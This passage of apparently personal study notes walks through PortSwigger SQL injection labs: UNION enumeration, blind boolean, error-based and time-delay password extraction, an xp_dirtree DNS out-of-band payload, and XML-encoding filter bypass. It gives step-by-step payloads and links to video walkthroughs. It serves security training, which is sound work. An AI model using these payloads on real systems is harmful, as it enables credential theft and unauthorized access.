Purpose: In this episode, we take SQL injection beyond data extraction and use it to bypass authentication entirely. By intercepting a login request in Burp Suite and manipulating the username field, we get logged in as the administrator account — without ever knowing, or needing, the correct password.
</details>

<details>
<summary>19. SQL Injection - Lab #8 SQLi attack, querying the database type and version on MySQL & Microsoft — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=MFTk_LNRW0g
Purpose: This lab contains a SQL injection vulnerability in the product category field. To solve the lab, we perform a UNION based SQL injection attack that queries the database type and version on Microsoft and MySQL databases.

</details>

<details>
<summary> 20. SQL Injection Attack - Querying the Database Type and Version MySQL and Microsoft — z3nsh3ll</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=4UxUpsCZQfI
Purpose: In this cyber security lab we run an SQL injection attack where we query the MYSQL version of the database running on the back end. 
</details>

</details>

#### Listing the contents of the database

Most database types (except Oracle) have a set of views called the information schema. This provides information about the database.

For example, you can query `information_schema.tables` to list the tables in the database:

```sql
SELECT * FROM information_schema.tables
```
This returns output like the following:
```txt
TABLE_CATALOG  TABLE_SCHEMA  TABLE_NAME  TABLE_TYPE
=====================================================
MyDatabase     dbo           Products    BASE TABLE
MyDatabase     dbo           Users       BASE TABLE
MyDatabase     dbo           Feedback    BASE TABLE
```
This output indicates that there are three tables, called `Products`, `Users`, and `Feedback`.

You can then query `information_schema.columns` to list the columns in individual tables:

```sql
SELECT * FROM information_schema.columns WHERE table_name = 'Users'
```
This returns output like the following:

```txt
TABLE_CATALOG  TABLE_SCHEMA  TABLE_NAME  COLUMN_NAME  DATA_TYPE
=================================================================
MyDatabase     dbo           Users       UserId       int
MyDatabase     dbo           Users       Username     varchar
MyDatabase     dbo           Users       Password     varchar
```
This output shows the columns in the specified table and the data type of each column.

##### Lab: SQL injection attack, listing the database contents on non-Oracle databases

This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response so you can use a UNION attack to retrieve data from other tables.

<details>
<summary>Lab details, screenshots & walkthrough 0.8</summary>

The application has a login function, and the database contains a table that holds usernames and passwords. You need to determine the name of this table and the columns it contains, then retrieve the contents of the table to obtain the username and password of all users.

To solve the lab, log in as the `administrator` user.

>Note: You can find some useful payloads on our [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: listing database contents (non-Oracle) — not solved](images/lab-0.8-database-contents/open-lab-0.8.png)

![Shop — Gifts with proxy](images/lab-0.8-database-contents/params-gift-active-proxy-0.8.png)

![Burp — send to Repeater](images/lab-0.8-database-contents/send-repeater-0.8.png)

![Repeater — single quote error](images/lab-0.8-database-contents/test-error-0.8.png)

![Repeater — comment --](images/lab-0.8-database-contents/test-comment-0.8.png)

![Repeater — ORDER BY 1](images/lab-0.8-database-contents/test-order-by-1-0.8.png)

![Repeater — ORDER BY 2](images/lab-0.8-database-contents/test-order-by-2-0.8.png)

![Repeater — ORDER BY 3 error](images/lab-0.8-database-contents/error-order-by-3-0.8.png)

![Repeater — UNION NULL,NULL](images/lab-0.8-database-contents/test-union-null-0.8.png)

![Repeater — UNION 'A','B'](images/lab-0.8-database-contents/test-union-string-0.8.png)

![Repeater — list information_schema.tables](images/lab-0.8-database-contents/test-listing-tables-0.8.png)

![Repeater — find users table](images/lab-0.8-database-contents/find-users-tables-0.8.png)

![Repeater — get credential columns](images/lab-0.8-database-contents/success-get-credential-columns-0.8.png)

![Shop — administrator credentials leaked](images/lab-0.8-database-contents/success-get-credential-administrator-0.8.png)

![Verify — administrator credentials](images/lab-0.8-database-contents/verify-credentials-0.8.png)

![Lab solved — logged in as administrator](images/lab-0.8-database-contents/success-login-credentials-0.8.png)

##### Tutorial

1. Send the `category=Gifts` request to **Repeater**; `ORDER BY 3--` → error (two columns).
2. `category=Gifts' UNION SELECT table_name,NULL FROM information_schema.tables--` → finds `users_zywkdp`.
3. Column names are `username_ulybzn` and `password_vvuamg`.
4. `category=Gifts' UNION SELECT username_ulybzn,password_vvuamg FROM users_zywkdp--`.
5. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary> 21. List Database Content For Further Exploitation! — Intigriti</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=cC0_pFyvFtA 
Purpose: we are going to have a look at how to examine a database for table and columns that can be further used in a UNION payload.
</details>

<details>
<summary>22. SQL Injection - Lab #9 SQL injection attack, listing the database contents on non Oracle databases — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=JduM_dO8glw
Purpose: This lab contains a SQL injection vulnerability in the product category field. To solve the lab, we perform a UNION based SQL injection attack on a PostgreSQL database that retrieves the usernames and passwords of all users of the application.

</details>

<details>
<summary> 23. SQL Injection: Listing Database Contents on Non-Oracle Databases | PortSwigger (OLD) — Michael Sommer</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=Kd810Iiv1dM
Purpose: This episode is the payoff for everything we built up in the previous two labs. Once we've confirmed we're not dealing with Oracle, we use `information_schema` — a standardized, read-only metadata schema shared by MySQL, PostgreSQL, and Microsoft SQL Server — to walk the full path from a UNION-based SQL injection to a complete credential dump.

We enumerate the database's tables via `information_schema.tables`, narrow down to the columns of a specific table via `information_schema.columns`, and finally extract a working username and password directly through the injection. We close out the lab by logging in as `administrator` using the credentials we just pulled out of the database — no error messages needed at any point, just one consistent syntax that works identically across three of the most common database engines out there.

</details>

</details>

## Blind SQL injection

In this section, we describe techniques for finding and exploiting blind SQL injection vulnerabilities.

### What is blind SQL injection?

Blind SQL injection when an application is vulnerable to SQL injection, but its HTTP responses do not contain the results of the relevant SQL query or the details of any database errors.

Many techniques such as `UNION` attacks are not effective with blind SQL injection vulnerabilities. This is because they rely on being able to see the results of the injected query within the application's responses. It is still possible to exploit blind SQL injection to access unauthorized data, but diffrent techniques must be used.

### Exploiting blind SQL injection by triggering conditional responses

Consider an application that uses cookies to gather analytics about usage. Requests to the application include a cookie header like this:
```txt
Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4
```
When a request containing a `TrackingId` cookie is processed, the application uses a SQL query to determine whether this is a known user:
```sql
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'
```
This query is vulnerable to SQL injection, but the results from the query are not returned to the user. However, the application does behave diffrently depending on whether the query returns any data. If you submit a recognized `TrackingId`, the query returns data and you receive a "Welcome back" message in the response.

This behaviour is enough to be able to exploit the blind SQL injection vulnerability. You can retrieve information by triggreing diffrent responses conditionally, depending on an injected condition.

#### Exploiting blind SQL injection by triggering conditional responses - Continued

To understand how this exploit works, suppose that two requests are sent containing the following `TrackingId` cookie values is turn:

```txt
…xyz' AND '1'='1
…xyz' AND '1'='2
```
- The first of these values causes the query to return results, because the injected `AND '1'='1` condition is true. As a result, the "Welcome back" message is displayed.
- The second value cause the query to not return any results, because the injected condition is false. The "Welcome back" message is not displayed.

This allows us to determine the answer to any single injected condition, and extract data one piece at a time.

For example, suppose there is a table called `Users` with the columns `Username` and `Password`, and user called `Administrator`. You can determine the password for this users by sending a series of inputs to test the password one character at a time.

To do this, start with the following input:

```sql
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm
```
This returns the "Welcome back" message, indicating that the injected condition is true, and so the first character of the password is greater than `m`.

Next, we send the following input:

```sql
xyz ' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't
```
This does not returns the "Welcome back" message, indicating that the injected condition is false, and so the first character of the password is not greater that `t`.

Eventually, we send the following input, which returns the "Welcome back" message, thereby confiriming that the first character of the password is `s`:

```sql
xyz ' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's
```
We cna continue this process to systematically determine the full password for the `Administrator` user.

>Notes: The `SUBSTRING` fuction is called `SUBSTR` On some types of database. For more details, see the SQL injection cheat sheet.

##### Lab: Blind SQL injection with conditional responses

This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

<details>
<summary>Lab details, screenshots & walkthrough 0.9</summary>

The results of the SQL query are not returned, and no error messages are displayed. But the application includes a `Welcome back` message in the page if the query returns any rows.

The database contains a different table `users`, with columns called `username` and `password`. You need to exploit the blind SQL injection vulnerability to find out the password of the `administrator` user.

>Note: You can find some useful payloads on our [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: blind SQLi with conditional responses — not solved](images/lab-0.9-blind-conditional-responses/open-lab-0.9.png)

![Login page](images/lab-0.9-blind-conditional-responses/go-my-login-0.9.png)

![Burp — send TrackingId to Repeater](images/lab-0.9-blind-conditional-responses/send-repeater-0.9.png)

![Repeater — normal TrackingId request](images/lab-0.9-blind-conditional-responses/test-request-normal-0.9.png)

![Repeater — single quote hides Welcome back](images/lab-0.9-blind-conditional-responses/test-single-quote-welcome-back-0.9.png)

![Repeater — --+ restores Welcome back](images/lab-0.9-blind-conditional-responses/test-comment-0.9.png)

![Repeater — verify users table](images/lab-0.9-blind-conditional-responses/verify-users-table-0.9.png)

![Repeater — LENGTH(password)>1](images/lab-0.9-blind-conditional-responses/test-length-gt-1-0.9.png)

![Repeater — LENGTH(password)>15](images/lab-0.9-blind-conditional-responses/test-length-gt-15-0.9.png)

![Repeater — LENGTH(password)>20 (false)](images/lab-0.9-blind-conditional-responses/test-length-gt-20-0.9.png)

![Repeater — LENGTH(password)>19](images/lab-0.9-blind-conditional-responses/test-length-gt-19-0.9.png)

![Repeater — SUBSTRING character extraction](images/lab-0.9-blind-conditional-responses/test-substring-progress-0.9.png)

![Python — blind conditional responses script](images/lab-0.9-blind-conditional-responses/python-script-0.9.png)

![Python — running extraction script](images/lab-0.9-blind-conditional-responses/run-python-script-0.9.png)

![Login — administrator](images/lab-0.9-blind-conditional-responses/login-administrator-0.9.png)

![Lab solved — logged in as administrator](images/lab-0.9-blind-conditional-responses/lab-solved-0.9.png)

##### Tutorial

1. Send a request with the `TrackingId` cookie to **Repeater**.
2. `TrackingId=7Itm5DEgpF70MXu9'` → "Welcome back" disappears.
3. `TrackingId=7Itm5DEgpF70MXu9'--+` → message returns.
4. `TrackingId=7Itm5DEgpF70MXu9' AND (SELECT 'a' FROM users LIMIT 1)='a'--+` → confirms `users`.
5. Length: `...WHERE username='administrator' AND LENGTH(password)>19)='a'--+` (true) and `>20` (false) → length 20.
6. Chars: `...AND (SELECT SUBSTRING(password,1,1)='a' FROM users WHERE username='administrator')='a'--+`.
7. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary> 24. Blind SQL Injection - How Does It Work? — z3nshell</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=W3zvXK9i75A
Purpose: In this video we explain the concept of blind SQL injection and make use of the Burp Academy labs to provide an example of how this vulnerability is exploited. 
</details>

<details>
<summary>25. SQL Injection - Lab #11 Blind SQL injection with conditional responses — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=LBG_n9fr8sM
Purpose: This lab contains a blind SQL injection vulnerability. To solve the lab, we perform a blind based SQL injection attack on  the database that retrieves the password of the administrator user on the application.

</details>

</details>

## Error-based SQL injection

Error-based SQL injection refers to cases where you're able to use error messages to either extract or infer sensitive data from database, even in blind contexts. The possibilities depend on the configuration of the database and the types of errors you're able to trigger:

- You may be able to induce the application to return a specific error response based on the result of a boolean expression. You can exploit this in te same way as the conditional responses we looked at in the previous section. For more information. see Exploiting blind SQL injection by triggering conditional errors.
- You may be able to trigger error messages that output the data returned by the query. This effectively turns otherwise blind SQL injection vulnerabilities into visible ones. For more information, see Extracting senstivie data via verbose SQL error messages.

#### Exploiting blind SQL injection by triggering conditional errors

Some applications carry out SQL queries but their behavior doesn't change, regardless of whether the query returns any data. The technique in the previous section won't work, because injecting diffrenet boolean conditions makes no difference to the application's responses.

It's often possible to induce the application to return a different response depending on whether a SQL error occurs. You can modify the query so that it causes a database error only if the condition is true. Very often, an unhandled error thrown by the database causes some difference in the application's response, such as an error message. This enables you to infer the truth of the injected condition.

#### Exploiting blind SQL injection by triggering conditional errors - Continued

To see how this works, suppose that two request are sent containing the following `TrackingId` cookie values in turn:

```sql
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```
These inputs use the `CASE` keyword to test a condition and return a different expression depending on whether the expression is true:

- With the first input, the `CASE` expression evaluates to `'a'`, which does not cause any error.
- With the second input, it evaluates to `1/0`, which causes a divide-by-zero error.

if the error causes a difference in the application's HTTP response, you can use this to determine whether the injected condition is true.

Using this technique, you can retrieve data by testing one character at a time:

```sql
xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1,1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a
```
>Note: There are diffrent ways of triggering conditional erros, and different techniques work best on different database types. For more details, see the SQL injection cheat sheet.

##### Lab: Blind SQL injection with conditional errors

This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

<details>
<summary>Lab details, screenshots & walkthrough 0.10</summary>

The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows, if the SQL query causes an error, then the application returns a custom error message.

The database contains a different table called `users`, with columns called `username` and `password`. You need to exploit the blind SQL injection vulnerability to find out the password of the `administrator` user.

To solve the labs, log in as the `administrator` user.

>Note: This lab uses an Oracle database. For more information, see the [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: blind SQLi with conditional errors — not solved](images/lab-0.10-blind-conditional-errors/01-access-lab-0.10.png)

![Open the lab page](images/lab-0.10-blind-conditional-errors/02-open-pages-0.10.png)

![Activate Burp proxy](images/lab-0.10-blind-conditional-errors/03-activate-proxy-0.10.png)

![Burp — send request to Repeater](images/lab-0.10-blind-conditional-errors/04-send-request-to-repeater-0.10.png)

![Repeater — single quote](images/lab-0.10-blind-conditional-errors/05-test-single-quote-0.10.png)

![Repeater — SQL comment --](images/lab-0.10-blind-conditional-errors/06-test-sql-comment-0.10.png)

![Repeater — true condition (500)](images/lab-0.10-blind-conditional-errors/07-test-true-condition-0.10.png)

![Repeater — false condition (200)](images/lab-0.10-blind-conditional-errors/08-test-false-condition-0.10.png)

![Repeater — LENGTH(password)>1](images/lab-0.10-blind-conditional-errors/09-password-length-greater-than-1-0.10.png)

![Repeater — LENGTH(password)>100](images/lab-0.10-blind-conditional-errors/10-password-length-greater-than-100-0.10.png)

![Python — password length result](images/lab-0.10-blind-conditional-errors/11-password-length-result-0.10.png)

![Python — length enumeration script](images/lab-0.10-blind-conditional-errors/12-password-length-enumeration-script-0.10.png)

![Repeater — SUBSTR character test](images/lab-0.10-blind-conditional-errors/13-test-substring-password-0.10.png)

![Python — character enumeration script](images/lab-0.10-blind-conditional-errors/14-password-character-enumeration-script-0.10.png)

![Python — administrator password extracted](images/lab-0.10-blind-conditional-errors/15-administrator-password-extracted-0.10.png)

![Login — administrator](images/lab-0.10-blind-conditional-errors/16-administrator-login-0.10.png)

![Lab solved — logged in as administrator](images/lab-0.10-blind-conditional-errors/17-login-success-0.10.png)

##### Tutorial

1. Send the `TrackingId` request to **Repeater**.
2. Conditional error (Oracle): `TrackingId=cf0TIM6uE9oXtwj5' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'--` → `500`; `(1=2)` → `200`.
3. Length: `...CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--`.
4. Chars: `...CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE 'a' END ...='a'--`.
5. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary> 26. Blind SQL Injection With Conditional Errors - Administrator Password Stolen — z3nshell</summary>

Platform: Youtube
Video: https://www.youtube.com/watch?v=HjXUtCKm1FM
Purpose: In this tutorial we demonstrate a blind SQL injection attack making use of 'conditional errors'. This is where we provoke the SQL server to leak information by forcing errors when SQL queries are matched.
</details>

<details>
<summary>27. SQL Injection - Lab #12 - Blind SQL injection with conditional errors — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=_7w-KEP_K5w
Purpose: In this video, we cover Lab #12 in the SQL injection track of the Web Security Academy. This lab contains a blind SQL injection vulnerability. To solve the lab, we perform a blind based SQL injection attack on  the database that retrieves the password of the administrator user on the application.
</details>

<details>
<summary>28. Blind SQL injection with conditional errors (Video solution, Audio) — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=HbaD3maRucc
Purpose: This video shows the lab solution of "Blind SQL injection with conditional errors" from Web Security Academy (Portswigger)
</details>

</details>

#### Extracting sensitive data via verbose SQL error messages

Misconfiguration of the database sometimes results in verbose error messages. These can provide information that may be useful to an attacker. For example, consider the following error message, which occurs after injecting a single quote into an `id` parameter.

```sql
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char
```
This shows the full query that the application constructed using our input. We can see that in this case, we're injecting into a single-quote string inside a `WHERE` statment. This makes it easier to construct a valid query containing a malicious payload.

Commenting out the rest of the query would prevent the superfluous single-quote from breaking the syntax.

#### Extracting sensitive data via verbose SQL error messages - Continued

Occasionally, you may be able to induce the application to generate an error message that contains some of the data that is returned by the query. This effectively turns an otherwise blind SQL injection vulnerability into a visble one.

You can use the `CAST()` function to achieve this. It enables you to convert one data type to another. For example, imagine a query containing the following statement:

```sql
CAST((SELECT example_column FROM example_table) AS int)
```
Often, the data that you're trying to read is a string. Attemping to convert this to an incompatible data type, such as an `int`, may cause an error similar to the following:

```sql
ERROR: invalid input syntax for type integer: "Example data"
```
This type of query may also be useful if a character limit prevents you from triggering conditional responses.

##### Lab: Visible error-based SQL injection

This lab contains a SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie. The results of the SQL query are not returned.

<details>
<summary>Lab details, screenshots & walkthrough 0.11</summary>

**Screenshots:**

![Lab: visible error-based SQL injection — not solved](images/lab-0.11-visible-error-based/01-access-lab-0.11.png)

![Burp — send TrackingId to Repeater](images/lab-0.11-visible-error-based/02-send-to-repeater-0.11.png)

![Repeater — single quote](images/lab-0.11-visible-error-based/03-single-quote-0.11.png)

![Repeater — SQL comment --](images/lab-0.11-visible-error-based/04-sql-comments-0.11.png)

![Repeater — CAST integer (false)](images/lab-0.11-visible-error-based/05-cast-integer-false-0.11.png)

![Repeater — CAST integer (true)](images/lab-0.11-visible-error-based/06-cast-integer-true-0.11.png)

![Repeater — clear cookie and retry](images/lab-0.11-visible-error-based/10-clear-cookie-retry-0.11.png)

![Repeater — extract username](images/lab-0.11-visible-error-based/07-extract-username-0.11.png)

![Repeater — LIMIT 1 username](images/lab-0.11-visible-error-based/08-limit-one-username-0.11.png)

![Repeater — extract password](images/lab-0.11-visible-error-based/09-extract-password-0.11.png)

![Login — administrator](images/lab-0.11-visible-error-based/11-administrator-login-0.11.png)

![Lab solved — logged in as administrator](images/lab-0.11-visible-error-based/12-lab-solved-0.11.png)

##### Tutorial

1. Send the `TrackingId` request to **Repeater**.
2. `TrackingId=...'` and `TrackingId=...--` to confirm.
3. `TrackingId=... ' AND CAST((SELECT 1) AS int)--`.
4. Username: `... ' AND 1=CAST((SELECT username FROM users) AS int)--`.
5. Password: `... ' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`.
6. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary>29. SQL Injection - Lab #18 Visible error-based SQL injection | Short Version — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=sAZV4z9rOVE
Purpose: In this video, we cover Lab #18 in the SQL injection module of the Web Security Academy. This lab contains a SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie. The results of the SQL query are not returned.
</details>

</details>

#### Exploiting blind SQL injection by triggering time delays

If the application catches database errors when the SQL query is executed and handles them gracefully, there won't be any difference in the application's response. This means the previous technique for inducing conditional errors will not work.

In this situation, it is often possible to exploit the blind SQL injection vulnerability by triggering time delays depending on whether an injected conditions is true or false. As SQL queries are normally processed synchronously by the application, delaying the execution of a SQL query also delays the HTTP response. This allows you to determine the truth of the injected condition based on the time taken to receive the HTTP response.

#### Exploiting blind SQL injection by triggering time delays - Continued

The techniques for triggering a time delay are specific to the type of database being used. For example, on Microsoft SQL Server, you can use the following to test a condition and trigger a delay depending on whether the expression is true:

```sql
'; IF (1=2) WAITFOR DELAY '0:0:10'--
'; IF (1=1) WAITFOR DELAY '0:0:10'--
```
- The fist of these inputs does not trigger a delay, because the condition `1=2` is false.
- The second input triggers a delay of 10 seconds, because the condition `1=1` is true.

Using this technique, we can retrieve data by testing one character at a time:

```sql
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1,1) > 'm') = 1 WAITFOR DELAY '0:0{delay}'--
```

> Note: There are various ways to trigger time delays within SQL queries, and diffrent techniques apply on different types of database. For more details, see the [SQL injection cheatsheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

##### Lab: Blind SQL injection with time delays and information retrieval

This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

<details>
<summary>Lab details, screenshots & walkthrough 0.12</summary>

The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows or causes an error. However, since the query is executed synchronously, it is possible to trigger conditional time delays to infer information.

The database contains a different table `users`, with columns called `username` and `password`. You need to exploit the blind SQL Injection vulnerability to find out the password of the `administrator` user.

> Note: You can find some useful payloads on our [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

**Screenshots:**

![Lab: blind SQLi with time delays — not solved](images/lab-0.12-blind-time-delays/access-lab-0.12.png)

![Burp — capture request to Repeater](images/lab-0.12-blind-time-delays/capture-request-repeater-0.12.png)

![Repeater — pg_sleep(10) time delay](images/lab-0.12-blind-time-delays/test-pg-sleep-time-delay-0.12.png)

![Repeater — false condition (fast)](images/lab-0.12-blind-time-delays/test-false-condition-0.12.png)

![Repeater — true condition (delayed)](images/lab-0.12-blind-time-delays/test-true-condition-0.12.png)

![Repeater — verify users table](images/lab-0.12-blind-time-delays/identify-users-table-0.12.png)

![Repeater — verify zeroday username](images/lab-0.12-blind-time-delays/verify-zeroday-username-0.12.png)

![Repeater — verify administrator username](images/lab-0.12-blind-time-delays/verify-administrator-username-0.12.png)

![Repeater — password length = 1](images/lab-0.12-blind-time-delays/test-password-length-1-0.12.png)

![Repeater — password length = 10](images/lab-0.12-blind-time-delays/test-password-length-10-0.12.png)

![Repeater — password length = 20](images/lab-0.12-blind-time-delays/confirm-password-length-20-0.12.png)

![Repeater — SUBSTRING character test](images/lab-0.12-blind-time-delays/test-password-character-0.12.png)

![Python — time-based extraction](images/lab-0.12-blind-time-delays/extract-password-python-0.12.png)

![Login — administrator](images/lab-0.12-blind-time-delays/administrator-login-page-0.12.png)

![Lab solved — logged in as administrator](images/lab-0.12-blind-time-delays/lab-completed-0.12.png)

##### Tutorial

1. Send the `TrackingId` request to **Repeater**.
2. Delay: `TrackingId=...'||(SELECT pg_sleep(10))||'` → ~10 s.
3. Conditional: `TrackingId=...'||CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--`.
4. Table/user: `TrackingId=...'||(SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users)--`, then add `WHERE username='administrator'`.
5. Length: `...WHEN LENGTH(password)=20 THEN pg_sleep(10)...`.
6. Chars: `...WHEN SUBSTRING(password,1,1)='a' THEN pg_sleep(10)...`.
7. Log in as `administrator` — **lab solved**.

##### Reference

<details>
<summary>30. SQL Injection - Lab #18 Visible error-based SQL injection | Short Version — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=xHzH00vyVHA
Purpose: In this video, we are going to have a look at how to retrieve data from a PostgreSQL database by monitoring DB sleeps using the pg_sleep() function. 
</details>

<details>
<summary>31. SQL Injection - Lab #14 Blind SQL injection with time delays and information retrieval — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=L2e6wrNj4BA
Purpose: In this video, we cover Lab #14 in the SQL injection track of the Web Security Academy. This lab contains a blind SQL injection vulnerability. To solve the lab, we exploit the time-based SQL injection vulnerability and output the password of the administrator user.
</details>

<details>
<summary>32. Blind SQL injection with time delays and information retrieval  — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=ogljCf4oR3E
Purpose: Blind SQL injection with time delays and information retrieval
</details>

</details>

#### Exploiting blind SQL injection using out-of-band (OAST) techniques

An application might carry out the same SQL query as the previous example but do it asynchronously. The application continues processing the user's request in the original thread. The query is still vulnerable to SQL Injection, but none of the techniques described so far will work. The application's response doesn't depend on the query returning any data, a database error occuring , or on the time taken to excute the query.

 In this situation, it is often possible to exploit the blind SQL Injection vulnerability by triggering out-of-band network interactions to a system that you control. These can be triggred based on an injected condition to infer information one piece at a time. More usefully, data can be exfiltrated directly within the network interaction.

 A variety of network protocols can be used for this purpose, but typically the most effective is DNS (domain name service). Many production networks allow free egress of DNS queries, because they're essential for the normal operation of production systems.

#### Exploiting blind SQL injection using out-of-band (OAST) techniques - Continued

The easiest and most reliable tool for using out-of-band techniques is Burp Collaborator. This is a server that provides custom implementations of various network services, including DNS. It allows you to detect when network interactions occur as a result of sending individual payloads to a vulnerable application. Burp Suite Professional includes a built-in client that's configured to work with Burp Collaborator.

The techniques for triggering a DNS query are specific to type of database being used. For example, the following input on Microsoft SQL Server can be used to cause a DNS lookup on a specified domain:

```sql
'; exec master..xp_dirtree '//0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net/a'--
```
This causes the database to perform a lookup for the following domain:
```sql
0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net
```
You can use Burp Collaborator to generate a unique subdomain and poll the Collaborator server to confirm when any DNS lookups occur.

##### Lab: Blind SQL injection with out-of-band interaction

This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

<details>
<summary>Lab details, screenshots & walkthrough 0.13</summary>

The SQL query is executed asynchronously and has no effect on the application's response. However, you can trigger out-of-band interactions with an external domain.

To solve the lab, exploit the SQL injection vulnerability to cause a DNS lookup to Burp Collaborator.

> Note: To prevent the Academy platform being used to attack third parties, our firewall blocks interactions between the labs and arbitary external systems. To solve the lab, you must use Burp Collaborator's default public server.

> You can find some useful payloads on our SQL injection cheat sheet[https://portswigger.net/web-security/sql-injection/cheat-sheet].

##### Tutorial

1. This lab requires **Burp Collaborator** (Burp Suite Professional).
2. **Not completed** — skipped because it needs Burp Collaborator's default public server.

##### Reference

<details>
<summary>33. SQL Injection - Lab #15 Blind SQL injection with out-of-band interaction — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=-t4cr5uRzzA
Purpose: This lab contains a blind SQL injection vulnerability. To solve the lab, we exploit the SQL injection vulnerability to cause a DNS lookup to Burp Collaborator.
</details>

<details>
<summary>34. Blind SQL injection with out-of-band interaction — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=dP4fGg11whc
Purpose: Blind SQL injection with out-of-band interaction
</details>

</details>

##### Lab: Blind SQL injection with out-of-band data exfiltration

This lab contains a blind SQL Injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

The SQL query is executed asynchronously and has no effect on the application's response. However, you can trigger out-of-band interactions with an external domain.

<details>
<summary>Lab details, screenshots & walkthrough 0.14</summary>

The database contains a different table called `users`, with columns called `username` and `password`. You need to exploit the blind SQL Injection vulnerability to find out the password of the `administrator` user.

To solve the lab, log in as the `administrator` user.

> Note: To prevent the Academy platform being used to attack third parties, our firewall blocks interactions between the labs and arbitrary external systems. To solve the lab, you must use Burp Collaborator's default public server.

##### Tutorial

1. This lab requires **Burp Collaborator** (Burp Suite Professional).
2. **Not completed** — skipped because it needs Burp Collaborator's default public server.

##### Reference

<details>
<summary>35. SQL Injection - Lab #16 Blind SQL injection with out of band data exfiltration — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=KOaDan0UqFs
Purpose: This lab contains a blind SQL injection vulnerability. To solve the lab, we exploit the out-of-band SQL injection vulnerability to output the administrator password.
</details>

<details>
<summary>36. Blind SQL injection with out-of-band data exfiltration — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=-ReGzKgrOd4
Purpose: This video shows the lab solution of "Blind SQL injection with out-of-band data exfiltration" from Web Security Academy (Portswigger)
</details>

</details>

## SQL injection in different contexts

In the previous labs, you need the query string to inject your malicious SQL payload. However, you can perform SQL Injection attacks using any controllable input that is processed as a SQL query by the application. For example, some websites take input in JSON or XML format and use this to query the database.

These different formats may provide different ways for you to obfuscate attacks that are otherwise blocked due to WAFs and other defense machanisms. Weak implementations often look for common SQL injection keywords within the request, so you may be able to bypass these filters by encoding or escaping characters in the prohibited keywords For Example, the following XML-based SQL injection uses an XML escape sequence to encode the `S` character in `SELECT`.

```xml
<stockCheck>
    <productId>123</productId>
    <storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId>
</stockCheck>
```
This will be decoded server-side before being passed to the SQL interpreter.

#### Lab: SQL injection with filter bypass via XML encoding

This lab contains a SQL injection vulnerability in its stock check feature. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables.

<details>
<summary>Lab details, screenshots & walkthrough 0.15</summary>

The database contains a `users` table, which contains the usernames and passwords of registered users. To solve the lab, perform a SQL injection attack to retrieve the admin user's credentials, then log in to their this account.

